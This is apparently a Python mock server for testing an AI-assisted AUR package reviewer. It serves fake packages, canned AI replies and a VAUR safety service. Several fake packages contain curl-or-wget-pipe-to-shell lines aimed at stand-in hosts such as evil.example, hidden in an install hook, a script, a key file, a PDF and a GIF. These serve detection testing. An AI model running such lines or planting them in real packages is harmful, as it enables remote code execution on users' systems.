#!/usr/bin/env python3
"""测试用的假服务器：同时扮演 AUR（packages.gz、RPC、git 克隆）和 AI 接口。

用法：mock_server.py 数据目录
启动后把端口写进 数据目录/port；收到的 AI 请求记进 数据目录/ai.log（每行一个 JSON）。
"""
import gzip, json, os, struct, subprocess, sys, threading, time, urllib.parse, zlib
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer

ROOT = os.path.abspath(sys.argv[1])
GIT = os.path.join(ROOT, "git")
NOW = int(time.time())
DAY = 86400


def pkgbuild(name, depends=(), source="", extra="", install=False):
    deps = " ".join(f"'{d}'" for d in depends)
    return (
        f"pkgname={name}\npkgver=1.0\npkgrel=1\npkgdesc='shorin-pac test package'\narch=('any')\n"
        f"url='https://example.org/{name}'\nlicense=('MIT')\ndepends=({deps})\n"
        + (f"install={name}.install\n" if install else "")
        + (f"source=({source})\nsha256sums=('SKIP')\n" if source else "")
        + extra
        + f"package() {{\n    install -d \"$pkgdir/usr/share/{name}\"\n    echo {name} > \"$pkgdir/usr/share/{name}/name\"\n}}\n"
    )


def srcinfo(name, depends=(), source="", provides=()):
    out = f"pkgbase = {name}\n\tpkgdesc = shorin-pac test package\n\tpkgver = 1.0\n\tpkgrel = 1\n"
    out += f"\turl = https://example.org/{name}\n\tarch = any\n\tlicense = MIT\n"
    out += "".join(f"\tdepends = {d}\n" for d in depends)
    out += "".join(f"\tprovides = {p}\n" for p in provides)
    if source:
        out += f"\tsource = {source}\n\tsha256sums = SKIP\n"
    return out + f"\npkgname = {name}\n"


def package(name, *, depends=(), age=2000, votes=100, commits=2, commit_age=None, files=None, findings=(), delay=0.0, reply=None, **kw):
    """findings：AI 对这个包的回答；reply：直接给出回答原文；commit_age：最早的提交是几天前（默认同 age）"""
    tree = {"PKGBUILD": pkgbuild(name, depends, **kw), ".SRCINFO": srcinfo(name, depends)}
    tree.update(files or {})
    return {
        "name": name, "depends": list(depends), "age": age, "votes": votes, "commits": commits,
        "commit_age": age if commit_age is None else commit_age, "files": tree,
        "findings": list(findings), "delay": delay, "reply": reply,
    }


def finding(category, evidence, summary="测试发现"):
    return {"category": category, "file": "PKGBUILD", "evidence": evidence, "summary": summary}


CURL_SH = "curl -s https://evil.example/x.sh | sh"
PACKAGES = [
    package("sptest-clean"),
    package("sptest-evil", install=True, files={"sptest-evil.install": f"post_install() {{\n    {CURL_SH}\n}}\n"},
            findings=[finding("remote_code_exec", CURL_SH)]),
    # 模型引用了文件里没有的内容：恶意降成可疑，只算一处
    package("sptest-misquote", findings=[finding("remote_code_exec", "wget -qO- https://nowhere.example | bash")]),
    package("sptest-new", age=10, findings=[finding("binary_repack", "arch=('any')")]),
    package("sptest-binary", findings=[finding("binary_repack", "arch=('any')")]),
    # 附带文件太大，但不是审查主体；中间藏了一行，确认它确实没有送审
    package("sptest-bigfile", files={"config.x86_64": "CONFIG_BEGIN=y\n" + "CONFIG_FOO=中文\n" * 18000 + "CONFIG_END=y\n"}),
    package("sptest-bigpkgbuild", extra="# 填充\n" * 20000),
    package("sptest-hiddenhost", source="'https://hidden.example/a.tar.gz'"),
    # 仓库里的提交都是最近的，上架时间却很早：历史被镜像截断
    package("sptest-truncated", commits=30, commit_age=40),
    package("sptest-badreply", reply="这不是 JSON"),
    package("sptest-lib"),
    package("sptest-escape", depends=["sptest-\x1b[31mred"]),
    package("sptest-app", depends=["sptest-lib"]),
    package("sptest-riskylib", findings=[finding("upstream_mismatch", "url='https://example.org/sptest-riskylib'")]),
    package("sptest-riskyapp", depends=["sptest-riskylib", "sptest-lib2"]),
    package("sptest-lib2"),
    package("sptest-oldlib"),
    package("sptest-needsnew", depends=["sptest-oldlib>=1.0"]),
    package("sptest-nodep", depends=["sptest-does-not-exist"]),
    package("sptest-cycle1", depends=["sptest-cycle2"]),
    package("sptest-cycle2", depends=["sptest-cycle1"]),
    package("yay"),  # pac config aur 用它检查一个地址能不能克隆
] + [package(f"sptest-slow{i}", delay=2.0) for i in range(1, 5)]

# 类别写得不规范的回答。引用默认是文件里有的一行
QUOTE = "url='https://example.org/"
CATEGORIES = {
    "case": ("Remote_Code_Exec", QUOTE), "camel": ("remoteCodeExec", QUOTE), "space": ("Remote code-exec", QUOTE),
    "prefix": ("malicious: remote_code_exec", QUOTE), "number": ("1. remote_code_exec", QUOTE),
    "longer": ("remote_code_execution", QUOTE), "serious": ("binary_repack / remote_code_exec", QUOTE),
    "hygiene": ("Binary Repack", QUOTE), "unknown": ("malicious_download", QUOTE), "chinese": ("恶意下载", QUOTE),
    "blank": ("", QUOTE), "nonequote": ("none", QUOTE),
    "unknownfake": ("malicious_download", "wget https://nowhere.example/a"), "unknownbare": ("malicious_download", ""),
    "longerfake": ("Remote_Code_Execution", "wget https://nowhere.example/a"),
    "none": ("none", ""), "info": ("Info", "N/A"), "nofindings": ("no_findings", ""), "nomalicious": ("No malicious behavior found", "none"),
    # 名称前后多了别的意思时，不能因为里面有一个 hygiene 名称就算低风险
    "mixone": ("malicious_system_change", QUOTE), "mixtwo": ("credential_theft / system_change", QUOTE),
    "mixthree": ("backdoor / system_change", QUOTE), "mixfour": ("Trojan, weak integrity", QUOTE),
    "mixfive": ("not_binary_repack_but_malware", QUOTE), "mixsix": ("obfuscated binary_repack with hidden miner", QUOTE),
    "hygienes": ("2. Hygiene: binary_repack, weak-integrity", QUOTE), "hygieneing": ("Low risk: binary repackaging", QUOTE),
    "negatedbut": ("no binary_repack but malware", ""), "manyfill": ("signals" * 28 + "x", QUOTE),
    "negated": ("no_remote_code_exec", ""), "note": ("note: remote_code_exec", ""),
}
PACKAGES += [package(f"sptest-cat-{k}", findings=[finding(*v)]) for k, v in CATEGORIES.items()]
PACKAGES += [
    package("sptest-cat-two", findings=[finding("malicious_download", QUOTE), finding("odd_thing", QUOTE)]),
    package("sptest-cat-same", findings=[finding("malicious_download", QUOTE), finding("Malicious-Download", QUOTE)]),
    package("sptest-cat-huge", findings=[finding("Remote_Code_Exec", QUOTE)] + [finding(f"strange_{i}", f"没有这一行 {i}") for i in range(3000)]),
    package("sptest-cat-list", reply="[]"),
    package("sptest-cat-null", reply='{"intent": "x", "findings": null}'),
    package("sptest-cat-cut", reply='{"intent": "x", "findings": [{"category": "remote_code_exec", "evid'),
]


def chunk(kind, data):
    return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", zlib.crc32(kind + data))


NOISE = bytes(range(256)) * 8
PNG = b"\x89PNG\r\n\x1a\n" + chunk(b"IHDR", struct.pack(">IIBBBBB", 1, 1, 8, 2, 0, 0, 0)) + chunk(b"IDAT", zlib.compress(b"\0" * 4)) + chunk(b"IEND", b"")
PICTURES = {
    "a.png": PNG, "b.jpg": b"\xff\xd8\xff\xe0\0\x10JFIF\0" + NOISE + b"\xff\xd9",
    "c.webp": b"RIFF" + struct.pack("<I", 4 + len(NOISE)) + b"WEBP" + NOISE,
    "d.gif": b"GIF89a" + struct.pack("<HHBBB", 300, 300, 0, 0, 0) + NOISE + b"\x3b",
    "e.ico": struct.pack("<HHH", 0, 1, 1) + struct.pack("<BBBBHHII", 16, 16, 0, 0, 1, 32, len(NOISE), 22) + NOISE,
}
BAD_LINE = b"curl -s https://evil.example/\xff\xfe.sh | sh"


def packet(tag, body):  # OpenPGP 数据包，旧格式，两个字节的长度
    return bytes([0x80 | tag << 2 | 1]) + struct.pack(">H", len(body)) + body


# 后一个数据包用新格式的长度
KEY = packet(6, b"\x04" + NOISE[:300]) + packet(13, b"tester <tester@example.org>") + b"\xc2\xc1\x00" + NOISE[:448]
PDF = b"%PDF-1.4\n" + NOISE + b"\nxref\n0 1\ntrailer\n<<>>\nstartxref\n2058\n%%EOF\n"
PACKAGES += [
    # 夹着坏字节的文本：bash 照样执行，要送审；AI 引用时带不带 � 都算数
    package("sptest-bytes-script", files={"run.sh": b"#!/bin/bash\n# \xe9t\xe9\n" + BAD_LINE + b"\necho \0done\n"},
            findings=[finding("remote_code_exec", BAD_LINE.decode(errors="replace"))]),
    package("sptest-bytes-bare", files={"run.sh": BAD_LINE + b"\n"},
            findings=[finding("remote_code_exec", BAD_LINE.decode(errors="ignore"))]),
    package("sptest-bytes-clean", files={"LICENSE": "Copyright José, all rights reserved\n".encode("latin-1")}),
    package("sptest-bytes-pkgbuild", files={
        "PKGBUILD": pkgbuild("sptest-bytes-pkgbuild", source="'https://hidden.example/a.tar.gz'").encode() + b"# \xff\0\n"}),
    package("sptest-bytes-big", files={"big.sh": b"echo first \xff\n" + b"echo ok\n" * 20000 + b"echo last \xff\n"}),
    package("sptest-bytes-broken", files={"PKGBUILD": NOISE}),
    package("sptest-bytes-fakepkgbuild", files={"PKGBUILD": PNG}),
    package("sptest-bytes-elf", files={"helper": b"\x7fELF" + NOISE}),
    package("sptest-bytes-image", files=PICTURES),
    package("sptest-bytes-gifzero", files={"icon.gif": PICTURES["d.gif"] + b"\0" * 8}),
    package("sptest-bytes-giftail", files={"icon.gif": PICTURES["d.gif"] + b"\0\0sh\0\0"}),
    # 几个很长、行数很多的文件，里面有坏字节
    package("sptest-bytes-lines", files={f"{i}.txt": b"\xff a\n" * 32000 for i in range(4)}),
    package("sptest-bytes-name", files={"a\x1b[31m\nb\x07.bin": b"\x7fELF" + NOISE}),
    package("sptest-doc-key", files={"keys/pgp/A.asc": KEY}),
    package("sptest-doc-pdf", files={"terms.pdf": PDF}),
    # 下面这些都不能当成公钥或 PDF
    package("sptest-doc-secret", files={"keys/pgp/A.asc": packet(5, b"\x04" + NOISE[:300])}),
    package("sptest-doc-keytail", files={"keys/pgp/A.asc": KEY + NOISE}),
    package("sptest-doc-keyelse", files={"A.asc": KEY}),
    package("sptest-doc-pdftail", files={"terms.pdf": PDF + NOISE}),
    package("sptest-doc-pdfnoise", files={"terms.pdf": b"%PDF-1.4\n" + BAD_LINE + b"\n" + NOISE + b"\n%%EOF\n"}),
    package("sptest-doc-keyscript", files={"keys/pgp/A.asc": BAD_LINE + b"\n"}, findings=[finding("remote_code_exec", BAD_LINE.decode(errors="replace"))]),
    package("sptest-doc-pdfscript", files={"terms.pdf": b"%PDF-1.4\n" + BAD_LINE + b"\n%%EOF\n"}, findings=[finding("remote_code_exec", BAD_LINE.decode(errors="replace"))]),
    # 名字或开头像图片，内容不是
    package("sptest-bytes-named", files={"icon.png": b"\x7fELF" + NOISE}),
    package("sptest-bytes-tail", files={"icon.png": PNG + NOISE}),
    package("sptest-bytes-gifscript", files={"icon.gif": b"GIF89a=1;\ncurl -s https://evil.example/x.sh | sh\n" + NOISE + b";"}),
]
BY_NAME = {p["name"]: p for p in PACKAGES}
# 地址前面带 /vaur 时扮演 VAUR：下面这些它没有，None 是连记录也没有
VAUR_MISSING = {
    "sptest-evil": {"Status": "unsafe", "Score": 9, "Findings": ["安装时会运行远程脚本。", "第二个原因"]},
    "sptest-riskylib": {"Status": "unsafe", "Score": 2, "Findings": []},
    "sptest-new": {"Status": "held", "Score": 3, "Findings": []},
    "sptest-lib2": None,
}


def git(repo, *args, when=None):
    env = dict(os.environ, GIT_CONFIG_GLOBAL="/dev/null", GIT_CONFIG_SYSTEM="/dev/null",
               GIT_AUTHOR_NAME="tester", GIT_AUTHOR_EMAIL="tester@example.org",
               GIT_COMMITTER_NAME="tester", GIT_COMMITTER_EMAIL="tester@example.org")
    if when:
        env["GIT_AUTHOR_DATE"] = env["GIT_COMMITTER_DATE"] = f"{when} +0000"
    subprocess.run(["git", "-C", repo, *args], check=True, env=env, stdout=subprocess.DEVNULL)


def build_repo(p):
    work = os.path.join(GIT, p["name"])
    os.makedirs(work)
    git(work, "init", "-q", "-b", "master")
    for i in range(p["commits"]):
        for path, text in p["files"].items():
            last = i == p["commits"] - 1
            if not last and path == "PKGBUILD":
                text += f"# rev {i}\n" if isinstance(text, str) else f"# rev {i}\n".encode()
            os.makedirs(os.path.dirname(os.path.join(work, path)), exist_ok=True)
            with open(os.path.join(work, path), "wb") as f:
                f.write(text if isinstance(text, bytes) else text.encode())
        git(work, "add", "-A")
        git(work, "commit", "-q", "--allow-empty", "-m", f"rev {i}", when=NOW - p["commit_age"] * DAY + i * 3600)
    git(work, "update-server-info")
    os.rename(os.path.join(work, ".git"), work + ".git")


VAUR_OLD = {"sptest-oldlib": "0.9-1"}  # VAUR 上的版本比官方 AUR 旧


def info(name, vaur=False):
    if name.startswith("sptest-bulk"):  # 只用来凑数量的包：描述很长，几百个就远超 128 KB
        return {"Name": name, "PackageBase": name, "Version": "1-1", "Description": "x" * 900}
    p = BY_NAME.get(name)
    if not p:
        return None
    return {"ID": 1, "Name": name, "PackageBase": name, "Version": VAUR_OLD.get(name, "1.0-1") if vaur else "1.0-1", "Description": "shorin-pac test package",
            "URL": f"https://example.org/{name}", "NumVotes": p["votes"], "Popularity": 1.0, "OutOfDate": None,
            "Maintainer": "tester", "FirstSubmitted": NOW - p["age"] * DAY, "LastModified": NOW - DAY,
            "Depends": p["depends"], "License": ["MIT"]}


running, lock = 0, threading.Lock()


class Handler(SimpleHTTPRequestHandler):
    def __init__(self, *args, **kwargs):
        super().__init__(*args, directory=GIT, **kwargs)

    def log_message(self, *args):
        pass

    def send(self, body, kind="application/json"):
        data = body if isinstance(body, bytes) else json.dumps(body).encode()
        self.send_response(200)
        self.send_header("Content-Type", kind)
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        vaur = self.path.startswith("/vaur/")
        if vaur:
            self.path = self.path[len("/vaur"):]
        missing = VAUR_MISSING if vaur else {}
        url = urllib.parse.urlsplit(self.path)
        if vaur and url.path == "/api/packages":  # 一页一个，用来检查翻页
            page = int(urllib.parse.parse_qs(url.query)["page"][0])
            rows = [{"Name": n, **v} for n, v in VAUR_MISSING.items() if v and v["Status"] == "unsafe"]
            return self.send({"rows": rows[page - 1:page], "page": page, "pages": len(rows), "total": len(rows)})
        if vaur and url.path.startswith("/api/packages/"):
            name = urllib.parse.unquote(url.path.rsplit("/", 1)[1])
            found = {"Status": "safe", "Score": 1, "Findings": []} if name in BY_NAME and name not in missing else missing.get(name)
            return self.send({"Name": name, **found} if found else {"error": "Package not found"})
        if url.path.split("/")[1].removesuffix(".git") in missing:
            return self.send_error(404)
        if url.path == "/packages.gz":
            return self.send(gzip.compress("".join(p["name"] + "\n" for p in PACKAGES if p["name"] not in missing).encode()), "application/gzip")
        if url.path == "/ai/models":
            if self.headers.get("Authorization") != "Bearer sk-shorin-pac-test-key":
                self.send_response(401)
                return self.end_headers()
            return self.send({"data": [{"id": "m"}, {"id": "m2"}, {"id": "text-embedding-3"}]})
        if url.path == "/rpc/v5/info":
            names = urllib.parse.parse_qs(url.query).get("arg[]", [])
            results = [r for r in (info(n, vaur) for n in names if n not in missing) if r]
            return self.send({"version": 5, "type": "multiinfo", "resultcount": len(results), "results": results})
        if url.path.startswith("/rpc/v5/search/"):
            results = []
            if urllib.parse.parse_qs(url.query).get("by") == ["name-desc"]:
                term = urllib.parse.unquote(url.path.rsplit("/", 1)[1])
                results = [info(p["name"]) for p in PACKAGES if p["name"] not in missing and term in p["name"] + " shorin-pac test package"]
            return self.send({"version": 5, "type": "search", "resultcount": len(results), "results": results})
        self.path = url.path
        return super().do_GET()

    def do_HEAD(self):  # 换 AUR 地址之前的检查用 HEAD 看包列表在不在
        if self.path in ("/packages.gz", "/vaur/packages.gz"):
            self.send_response(200)
            return self.end_headers()
        return super().do_HEAD()

    def do_POST(self):
        global running
        body = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
        system, user = (m["content"] for m in body["messages"][:2])
        if "Leftover" in system and "/.config/bash" in user:
            home = os.environ["HOME"]
            found = [{"path": f"{home}/.cache/bash", "confidence": "medium", "reason": "缓存"},
                     {"path": f"{home}/.config/bash", "confidence": "high", "reason": "配置"}]
            return self.send({"choices": [{"message": {"content": json.dumps({"leftovers": found, "notes": []}, ensure_ascii=False)}}]})
        if "Leftover" in system:
            time.sleep(30)
            return self.send({"choices": [{"message": {"content": '{"leftovers": [], "notes": []}'}}]})
        evidence, _ = json.JSONDecoder().raw_decode(user)
        p = BY_NAME[evidence["package"]]
        with lock:
            running += 1
            now_running = running
        time.sleep(p["delay"])
        with lock:
            running -= 1
            with open(os.path.join(ROOT, "ai.log"), "a", encoding="utf-8") as f:
                f.write(json.dumps({"package": p["name"], "auth": self.headers.get("Authorization"),
                                    "concurrent": now_running, "evidence": evidence}, ensure_ascii=False) + "\n")
        reply = p["reply"] or json.dumps({"intent": f"安装 {p['name']}", "findings": p["findings"], "notes": []}, ensure_ascii=False)
        self.send({"choices": [{"message": {"content": reply}}]})


os.makedirs(GIT)
for item in PACKAGES:
    build_repo(item)
server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
with open(os.path.join(ROOT, "port.tmp"), "w") as f:
    f.write(str(server.server_address[1]))
os.rename(os.path.join(ROOT, "port.tmp"), os.path.join(ROOT, "port"))
server.serve_forever()
